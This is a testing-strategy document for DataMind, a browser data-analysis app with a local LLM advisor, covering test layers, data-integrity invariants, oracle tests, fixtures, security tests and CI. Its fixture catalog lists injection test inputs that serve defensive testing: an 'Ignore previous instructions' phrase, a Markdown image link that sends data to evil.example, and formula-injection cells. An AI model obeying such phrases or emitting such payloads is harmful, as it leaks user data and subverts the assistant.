# DataMind — Testing Strategy

| | |
|---|---|
| Status | v0.3: approved with M0-review corrections |
| Date | 2026-12-15 |
| Principle | A feature is complete only when automated tests prove its behaviour, especially numbers, data preservation and reversibility. A UI that looks right is not evidence. |

## 1. Test layers

| Layer | Tool | Environment | What it covers | Runs in CI |
|---|---|---|---|---|
| Unit | Vitest | Node | Pure TS: spec schemas, SQL compilers, number and date parsing, formatting, verifier, controller (Fake provider), sanitizers | ✓ every push |
| Engine integration | Vitest + DuckDB-WASM (Node build, same version as production) | Node | Import staging and typing, profiles, every cleaning step, every analysis SQL, checksums, replay | ✓ every push |

*Engine integration note:* Parquet is a DuckDB extension. Loading the vendored extension in the
Node build has not been verified yet; that happens in M1. If it does not load there, the
Parquet-dependent engine tests move to Vitest browser mode, which uses the same loader as
production.

| Property-based | fast-check (inside Vitest) | Node | Invariants of transforms and versioning on random tables | ✓ every push (bounded runs); nightly (extended) |
| Reference oracle | Vitest comparing against committed JSON produced by Python (uv) | Node | Statistics and ML correctness vs pandas, scipy, statsmodels, scikit-learn | ✓ (expected values committed; regenerated manually) |
| Browser integration | Vitest browser mode (Playwright Chromium) | Real browser | OPFS, Dexie, workers, SheetJS in a worker, Web Locks, quota handling, commit protocol | ✓ every push |
| End-to-end | Playwright | `dist/` served by `scripts/serve-dist.ts`, which **applies `public/_headers`** and Pages' not-found rules (the nearest `404.html`, otherwise the SPA fallback). `vite preview` ignores `_headers`, so it is not used for E2E. The smoke suite also runs against the deployed Pages preview URL. | User flows, privacy network test, CSP (zero violations), persistence across reloads, export/import, the **no-WebGPU suite** (NFR-AI-001) | ✓ every push (smoke); full suite on PR |
| Accessibility | @axe-core/playwright + keyboard scripts | Real browser | WCAG checks on primary screens, focus order, dialogs | ✓ PR |
| Visual regression | Playwright screenshots (light and dark) | Real browser | Shell, tables, charts, dialogs | ✓ PR (threshold-based) |
| Agent evals | Custom runner (Playwright-driven, real WebGPU) | Local machine with a GPU | Intent, tool selection, verification, refusals, injection, latency | ✗ manual per milestone or model change |
| Performance | Benchmark scripts (Playwright + `performance.mark`) | Local, plus CI trend on fixed fixtures | Import, query and render timings vs NFR-PERF | Trend only (CI timing is noisy) |

## 2. Critical invariants under test

| Invariant (DATA_INTEGRITY §1) | Test |
|---|---|
| I1 Original immutable | After any sequence of operations, the stored original's SHA-256 equals the upload hash (browser integration) |
| I2/I3 Immutable, reproducible versions | For random step sequences: replaying from the original gives the same row checksum (`dm-rowsha256-v1`). Earlier versions are unchanged after later steps (property). |
| I4 No silent loss | For every step without high-risk approval: row count and the `_dm_row_id` set are preserved, and the number of non-null cells is not reduced except by declared failures (property) |
| Undo correctness | apply → undo → checksum equals the pre-apply checksum. Redo restores the post-apply checksum (property). |
| I5 No silent ambiguity | Ambiguity fixtures always produce `needsDecision`. Import refuses to proceed without a decision (unit + E2E). |
| I6 Evidence completeness | Every tool and analysis output parses against the `EvidenceRecord` schema, and its row counts are consistent (`used ≤ afterFilters ≤ datasetRows`) |
| I7 Rejects captured | Ragged-CSV and cast-failure fixtures produce the exact expected reject lines and values |
| I8 Atomic commit | Fault injection (throw between file write and metadata commit) leaves no visible partial version, and tmp is swept on reload (browser integration) |
| Exact numerics | DECIMAL sums are exact. BIGINT above 2^53 round-trips as a string or BigInt. Money sums match the oracle exactly, not just within tolerance. |

## 3. Reference-oracle testing

- `tests/oracle/` contains a uv-managed Python project (`pyproject.toml`, lockfile) with
  numpy, pandas, scipy, statsmodels, scikit-learn and **pymannkendall** (MIT, for the
  Mann–Kendall test with tie correction). Python is **dev-only** and is never shipped or
  required for building the app. Wheels for Python 3.14 on Windows were verified (numpy 2.5.5,
  pandas 3.1.2, scipy 1.18.1, scikit-learn 1.10.0, statsmodels 0.15.0).
- `uv run python tests/oracle/generate.py` reads the fixtures and writes
  `tests/oracle/expected/*.json`: profiles, quantiles, correlations with p-values, Mann–Kendall
  and Theil–Sen results, OLS coefficients, SE and CI, k-means, ETS forecasts, and so on.
- **Algorithms with randomness or optimisation are compared on fixed inputs, not seeds.**
  Random number generators differ between Python and JS, so equal seeds do not give equal runs.
  - **k-means:** both sides receive the same explicit initial centroids (sklearn
    `init=<array>, n_init=1`; `ml-kmeans` with `initialization: <array>`). Labels are compared
    after canonical relabelling, centroids within tolerance.
  - **ETS:** the forecast recursion is compared with **fixed smoothing parameters** (α, β, γ
    and the initial states passed explicitly) and must match within `1e-9`. Parameter
    estimation is tested separately, against the optimiser's objective value with a looser,
    documented tolerance, because optimisers may stop at different points.
  - **Mann–Kendall:** `pymannkendall.original_test` (S, variance with tie correction, z, p) and
    `scipy.stats.theilslopes` for the slope.
- Expected JSON files are **committed**, so CI needs only Node. Regeneration happens when
  fixtures or methods change, and the diff is reviewed in the PR.
- **Tolerances** are declared per metric in the test, never globally:
  - exact for counts, sums of decimals and integer aggregates
  - `1e-9` relative for float aggregates
  - `1e-6` for p-values and test statistics
  - model-specific tolerances for iterative algorithms, with a justification comment
- **Method alignment is documented** for each oracle comparison: quantile interpolation method,
  ddof for standard deviation, tie handling for Spearman and Mann–Kendall, histogram binning
  rule.

## 4. Fixture catalog

Fixtures are generated by `scripts/fixtures/generate.ts`, a seeded, deterministic Node script
that uses SheetJS to write XLSX and XLS. Small fixtures are committed under
`tests/fixtures/data/`. Large ones are generated on demand into `tests/fixtures/generated/`,
which is gitignored.

**Fixtures SheetJS cannot generate faithfully.** These are committed as binary files with a
README stating their origin and license:

| Fixture | Problem | Approach |
|---|---|---|
| Password-protected XLSX | SheetJS CE cannot write encrypted files | Encrypted once with `msoffcrypto-tool` (MIT, oracle env) |
| XLSM with a real VBA project | Needs a `vbaProject.bin` | SheetJS writes it from a small `vbaProject.bin` taken from a permissively licensed test corpus, or a committed Excel-authored file. Chosen in M1. |
| Legacy XLS structure | **Measured in M0:** SheetJS's BIFF8 writer dropped the hidden-row flag and the formula text, so the reader could not be tested on them | A small committed Excel- or LibreOffice-authored `.xls` |

| Group | Fixtures |
|---|---|
| Clean baselines | `retail_sales_clean.csv` / `.xlsx` (dates, regions, products, price, qty, revenue), `hr_survey_clean.xlsx`, `web_analytics_clean.csv` |
| Encodings | UTF-8, UTF-8 with BOM, UTF-16LE, windows-1252 (accented names, € symbol), ISO-8859-1, deliberately mis-declared |
| Delimiters and dialects | `,` `;` `\t` `|`, quoted fields with embedded delimiters and newlines, escaped quotes, no header, title rows above the header, trailing notes below the data |
| Ragged and malformed | Extra or missing fields, unterminated quotes, NUL bytes, mixed line endings |
| Types | Numbers with thousands separators (both locales), `%`, currency symbols, negatives in parentheses `(1,234)`, scientific notation, `N/A` / `-` / empty tokens, booleans in many spellings, IDs with leading zeros (must stay text) |
| Dates | ISO, `DD/MM/YYYY`, `MM/DD/YYYY`, all-ambiguous (days ≤ 12), two-digit years, Excel serials (1900 and 1904 systems), mixed formats in one column, datetimes with and without seconds, implausible and future dates |
| Excel structure | Multiple sheets (related and unrelated), multi-row headers, merged header cells, merged data cells, blank rows and columns, multiple tables on one sheet, hidden rows and columns, formulas with and without cached values, XLSM with a macro, legacy XLS |
| Quality issues | Missing values (MCAR pattern), exact duplicates, key duplicates, category variants (`North`, `north `, `NORTH`, `Nrth`), whitespace, outliers, constant column, all-null column |
| Invalid and hostile | Empty file, 0-byte file, renamed binary, truncated XLSX, corrupt ZIP, **zip bomb** (high-ratio entry), password-protected XLSX, oversized-cells workbook, extremely long cell (10 MB string), extremely wide (5,000 columns) |
| Injection | Headers and cells containing "Ignore previous instructions…", Markdown image exfiltration `![x](https://evil.example/?d=…)`, HTML/script tags, formula-injection cells (`=HYPERLINK(…)`, `+cmd`, `@SUM`), bidi-override characters |
| Large (generated) | 100k, 1M and 5M rows × 12 columns CSV (the M0 benchmark shape). Boundary files at each Large-tier bound and just above it (ARCHITECTURE §9.2). A **text-heavy** 1M-row CSV with long strings, for the memory bound. XLSX with 50k, 300k and 600k rows (7.8, 47 and 94 MB). |

Each fixture has a sidecar `*.expect.json` with the expected detection report, ImportSpec
decisions, row counts, rejects and errors.

## 5. Property-based tests (fast-check)

- **Generators:** random typed tables with nulls, unicode and whitespace edge cases, and random
  valid step sequences.
- **Properties:**
  - checksum determinism (same input means same checksum)
  - replay equivalence
  - undo/redo laws
  - row-id preservation
  - low-risk steps never change the row count
  - `trim` is idempotent
  - `standardize_categories` with an identity mapping is a no-op
  - QuerySpec compile → execute is equivalent to a naive JS reference on small tables (dual
    computation)
  - formatting round-trip for numbers

## 6. Security and privacy tests

| Test | Assertion |
|---|---|
| **Network privacy (E2E)** | With Playwright request interception during full flows (import, clean, explore, dashboard, advisor with the Fake provider, export): every request matches a `connect-src` source in ARCHITECTURE §10.1, **including requests made by the service worker** (visible to `context.on('request')` without any flag in Playwright 1.66, measured in M0 Part B), and **no request URL or body contains the fixture's unique canary strings** |
| **No-WebGPU suite (NFR-AI-001)** | The complete v0.1 E2E suite runs with WebGPU unavailable (an init script removes `navigator.gpu`, and Chromium runs with WebGPU disabled). Every deterministic flow passes, Guided Ask answers the reference questions, and there are zero requests to model hosts. |
| CSP present and strict | The built `_headers` parses, fits the Pages limits (≤ 100 rules, ≤ 2,000 characters per line), and contains no `'unsafe-eval'` and no `blob:` in `connect-src` or `worker-src`. A `securitypolicyviolation` listener records **zero violations** during every E2E flow. A test page attempting `fetch('https://example.com')` is blocked. |
| **CSP violation channels** (M0 Part B) | Three channels are combined, because no single one sees everything: (1) a `securitypolicyviolation` listener in the page, (2) CSP messages on the page console, and (3) locally only, `scripts/serve-dist.ts --report-csp` appends `report-uri /__csp` and the test asserts the collected reports are empty. **Measured:** a violation inside the service worker reached only channel 3. A deployed site has no report collector, so against `DM_BASE_URL` worker and service-worker violations show up only indirectly: a failed engine stage, or a request outside the allowlist. The deployed run therefore also asserts that the served CSP equals `public/_headers` byte for byte, which carries the local result over to the deployment. |
| Injection fixtures | Imported headers and values render as literal text (DOM assertions). The advisor with the Fake provider replaying malicious outputs never renders links or images. The verifier removes claims with URLs. The Interpret schema rejects non-enum columns. |
| Formula injection | Exported CSV and XLSX cells beginning with `= + - @ \t \r` are escaped |
| Hostile files | Zip bomb, oversize and truncated files are rejected before a full parse, within the time limit, and the worker is terminated cleanly |
| Workspace import | Tampered hash, wrong format version, oversized entries and malformed JSON are each rejected with a specific error |
| Dependencies | `npm audit --omit=dev` in CI (runtime dependencies, any severity). A size check fails if any `dist/` file is ≥ 24 MiB. The service worker's SRI check is tested with a tampered engine binary, which must be refused and must not be cached (E2E, M0 Part B). The build-time hash check of the vendored parquet extension fails on a modified file (checked by hand in M0 Part B: exit 1, existing file untouched). Static guards (`tests/unit/security-policy.test.ts`): the `_headers` CSP equals ARCHITECTURE §10.1 exactly, the engine version is pinned identically in `package.json`, `sw.js` and the app, React stays out of `src/engine` and `src/agent`, and WebLLM is imported only by its provider and the LLM worker. |

## 7. Agent testing

| Level | Approach |
|---|---|
| Controller unit tests | Fake provider returns scripted JSON. Covers every state transition (§4 of AGENT_DESIGN), the budget limits, timeouts, cancellation, repair retry, fallback to Guided Ask, and decline/clarify paths. The Fake provider can also simulate a lost GPU device mid-question: the answer falls back to Guided Ask and no further LLM call is made. |
| Schema tests | Dynamic enum generation per dataset. Zod → JSON Schema → valid grammar input. The grammar schema contains **no** `maxLength`, `minLength`, `maxItems` or `minItems` (they cost 43–93 s of compile time in M0), while Zod still rejects over-long output. The provider strips exactly one leading think block. Rejection of invented columns and values. |
| Playbook tests | Intent → exact expected tool calls for each playbook, given fixture schemas |
| Verifier tests | Table-driven: number formats (`6.5%`, `−84,210.40`, `84.2K`, `0.065`), rounding equivalence, exemptions, causal lexicon downgrade, URL stripping, kind rules |
| Deterministic narrator | Snapshot tests per playbook. Every number appears in the facts. |
| Live evals | AGENT_DESIGN §13: ~120 questions × tiers. Metrics are reported and compared to the committed baseline. A regression beyond a threshold blocks a model or prompt change. |

## 8. UI testing

- **E2E flows** (Playwright): import wizard with decisions, Cleaning Studio apply, confirm, undo
  and redo, Explorer group-by to chart to save analysis, dashboard auto-generate, edit, save,
  reload and export, Advisor (Fake provider in CI), settings (storage, model management with a
  mocked WebGPU probe), workspace export and import into a fresh browser context.
- **Accessibility:** axe on each primary screen in both themes. Keyboard-only scripts for the
  import wizard, a cleaning confirm dialog, and dashboard edit (move and resize with keys).
- **Visual regression:** stable screenshots with a deterministic fixture and fonts. Reviewed on
  diff.
- **Component tests** only where logic lives in components (filter builder, mapping table).
  Prefer testing logic in `src/engine`.

## 9. Performance benchmarks

- Scripts: `npm run bench` imports and queries the generated large fixtures in Chromium. It
  records time to preview, time to v1, peak JS heap (where measurable), p50/p95 aggregation
  latency, and first render of dashboards.
- Results are written to `tests/bench/results/<date>.json` (gitignored). Milestone summaries go
  into DECISIONS against the NFR-PERF targets.
- Model micro-benchmarks (prefill and decode tokens per second, grammar init) are recorded per
  device from the eval runner.

## 10. CI pipeline (GitHub Actions)

```
push / PR                                    (.github/workflows/ci.yml; in place from M0 Part B)
 ├─ install (npm ci, cache)
 ├─ biome ci · tsc --noEmit (TypeScript 7)
 ├─ vitest (unit; engine, property and oracle tests join from M1)
 ├─ build: vendor + hash-check parquet ext · vite · dist size check (< 24 MiB per file)
 ├─ npm audit --omit=dev
 ├─ playwright smoke on Chromium (production build, enforced _headers, CSP report collector)
 ├─ later: vitest browser, full E2E suite, axe, visual, Firefox and WebKit jobs
 └─ on failure: Playwright report uploaded as an artifact (7 days)
Actions are pinned to commit SHAs. The workflow token is read-only.
Cloudflare Pages: builds every push; main → production, PR → preview URL
Branch protection: main requires the CI checks to pass
```

- **CI minutes.** Free and unlimited for public repositories. Private repositories get
  2,000 min/month on GitHub Free, which is enough if E2E runs are kept lean (OD-4).
- **Playwright browsers.**
  - **CI:** Playwright-managed Chromium (the full suite) and Firefox (the non-AI suite). A
    **WebKit** smoke job runs as a non-blocking, best-effort job (NFR-COMP-001); it is not a
    substitute for Safari.
  - **Locally:** the installed **Edge and Chrome** via `channel: 'msedge' | 'chrome'`, so no
    browser download lands on drive C:. M0 used this for every spike. Set
    `PLAYWRIGHT_BROWSERS_PATH` to D: only if Firefox or WebKit is needed locally.
  - **WebGPU and live-model runs** happen locally only. M0 showed headless Edge reaches the real
    GPU on this laptop, so they can run headless. M0 also caused GPU driver resets on this laptop
    (FEASIBILITY §6.7), so eval runs record resets, run one model at a time, and stop after a
    device loss instead of retrying.

## 11. Definition of done (per feature)

- [ ] Requirement IDs referenced in the PR
- [ ] Unit and engine tests for logic, oracle tests for statistics, and property tests for
      transforms
- [ ] E2E test for each user-visible flow, axe-clean
- [ ] Error, empty and loading states implemented and tested
- [ ] Evidence emitted for every analytical result
- [ ] Privacy E2E test still green
- [ ] Docs updated (requirements status, DECISIONS, ROADMAP)
- [ ] Verified on the Pages preview deployment
